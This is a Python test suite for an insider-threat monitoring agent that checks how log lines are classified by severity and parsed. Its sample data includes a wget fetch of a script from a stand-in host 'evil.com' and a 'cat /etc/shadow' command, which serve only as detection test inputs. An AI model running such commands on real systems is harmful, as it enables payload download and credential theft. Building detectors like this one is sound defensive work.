#!/usr/bin/env python3
"""
Test script for the enhanced Insider Threat Monitoring Agent
Tests log parsing, severity classification, and basic functionality
"""

import sys
import os

# Add parent directory to path to import agent module
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from agent import LogSeverityClassifier, InsiderThreatAgent

def test_severity_classification():
    """Test the severity classification function"""
    print("=" * 60)
    print("Testing Log Severity Classification")
    print("=" * 60)

    test_cases = [
        # HIGH severity tests
        ("Jan 21 10:30:45 kaliVM sshd[1234]: Failed password for invalid user admin from 192.168.1.100", "auth", "high"),
        ("Jan 21 10:31:00 kaliVM sudo: user : 3 incorrect password attempts", "auth", "high"),
        ("Jan 21 10:32:00 kaliVM sshd[5678]: Failed password for root from 192.168.1.100", "auth", "high"),
        ("Jan 21 10:33:00 kaliVM systemd: audit.service disabled", "syslog", "high"),

        # MEDIUM severity tests
        ("Jan 21 10:40:00 kaliVM apt: Installed package: nmap", "syslog", "medium"),
        ("bash -c 'wget http://evil.com/script.sh'", "bash_history", "medium"),
        ("cat /etc/shadow", "bash_history", "medium"),
        ("Jan 21 10:45:00 kaliVM kernel: usb 1-1: new high-speed USB device", "syslog", "medium"),

        # LOW severity tests
        ("Jan 21 10:50:00 kaliVM sshd[9999]: Accepted password for user from 192.168.1.50", "auth", "low"),
        ("Jan 21 10:51:00 kaliVM systemd: Started User Manager for UID 1000", "syslog", "low"),
        ("ls -la", "bash_history", "low"),
        ("Jan 21 10:52:00 kaliVM CRON[1111]: (root) CMD (test -x /usr/sbin/anacron)", "syslog", "low"),
    ]

    passed = 0
    failed = 0

    for log_line, log_type, expected_severity in test_cases:
        severity, reason = LogSeverityClassifier.classify(log_line, log_type)

        status = "✓ PASS" if severity == expected_severity else "✗ FAIL"
        if severity == expected_severity:
            passed += 1
        else:
            failed += 1

        print(f"\n{status}")
        print(f"  Log: {log_line[:80]}")
        print(f"  Type: {log_type}")
        print(f"  Expected: {expected_severity}, Got: {severity}")
        print(f"  Reason: {reason[:100]}")

    print("\n" + "=" * 60)
    print(f"Results: {passed} passed, {failed} failed")
    print("=" * 60)

    return failed == 0

def test_log_parsers():
    """Test log parsing functions"""
    print("\n" + "=" * 60)
    print("Testing Log Parsers")
    print("=" * 60)

    agent = InsiderThreatAgent()

    test_logs = [
        ("auth", "Jan 21 10:30:45 kaliVM sshd[1234]: Failed password for user from 192.168.1.1"),
        ("syslog", "Jan 21 10:30:45 kaliVM kernel: [12345.678] USB device detected"),
        ("bash_history", "sudo apt-get install nmap"),
        ("ufw", "Jan 21 10:30:45 kaliVM kernel: [UFW BLOCK] IN=eth0 OUT= SRC=192.168.1.100"),
    ]

    passed = 0
    failed = 0

    for log_type, log_line in test_logs:
        parsed = agent.parse_log_line(log_line, log_type)

        if parsed:
            status = "✓ PASS"
            passed += 1
        else:
            status = "✗ FAIL"
            failed += 1

        print(f"\n{status}")
        print(f"  Type: {log_type}")
        print(f"  Line: {log_line[:80]}")
        if parsed:
            print(f"  Parsed: {list(parsed.keys())}")
        else:
            print(f"  Parsed: None (parsing failed)")

    print("\n" + "=" * 60)
    print(f"Results: {passed} passed, {failed} failed")
    print("=" * 60)

    return failed == 0

def test_log_entry_creation():
    """Test log entry creation with severity classification"""
    print("\n" + "=" * 60)
    print("Testing Log Entry Creation")
    print("=" * 60)

    agent = InsiderThreatAgent()

    test_line = "Jan 21 10:30:45 kaliVM sshd[1234]: Failed password for invalid user admin from 192.168.1.100"
    log_type = "auth"

    # Parse the log
    parsed = agent.parse_log_line(test_line, log_type)
    if not parsed:
        print("✗ FAIL: Could not parse log line")
        return False

    # Classify severity
    severity, reason = LogSeverityClassifier.classify(test_line, log_type)

    # Create log entry
    log_entry = agent.create_log_entry(parsed, log_type, severity, reason)

    print("\nCreated Log Entry:")
    print(f"  Event Type: {log_entry['event_type']}")
    print(f"  Severity: {log_entry['severity']}")
    print(f"  Details: {log_entry['details'][:100]}")
    print(f"  Username: {log_entry['username']}")
    print(f"  Agent: {log_entry['agent']}")
    print(f"  Raw Data Keys: {list(log_entry['raw'].keys())}")

    # Validate required fields
    required_fields = ['username', 'event_type', 'details', 'severity', 'agent', 'raw']
    missing = [f for f in required_fields if f not in log_entry]

    if missing:
        print(f"\n✗ FAIL: Missing required fields: {missing}")
        return False

    if log_entry['severity'] != 'high':
        print(f"\n✗ FAIL: Expected severity 'high', got '{log_entry['severity']}'")
        return False

    print("\n✓ PASS: Log entry created successfully with all required fields")
    print("=" * 60)
    return True

def main():
    """Run all tests"""
    print("\n" + "#" * 60)
    print("# Enhanced Insider Threat Agent - Test Suite")
    print("#" * 60)

    results = []

    # Run tests
    results.append(("Severity Classification", test_severity_classification()))
    results.append(("Log Parsers", test_log_parsers()))
    results.append(("Log Entry Creation", test_log_entry_creation()))

    # Print summary
    print("\n" + "#" * 60)
    print("# Test Summary")
    print("#" * 60)

    for test_name, passed in results:
        status = "✓ PASS" if passed else "✗ FAIL"
        print(f"{status} - {test_name}")

    all_passed = all(result[1] for result in results)

    print("\n" + "#" * 60)
    if all_passed:
        print("# ALL TESTS PASSED!")
    else:
        print("# SOME TESTS FAILED")
    print("#" * 60)

    return 0 if all_passed else 1

if __name__ == "__main__":
    exit(main())
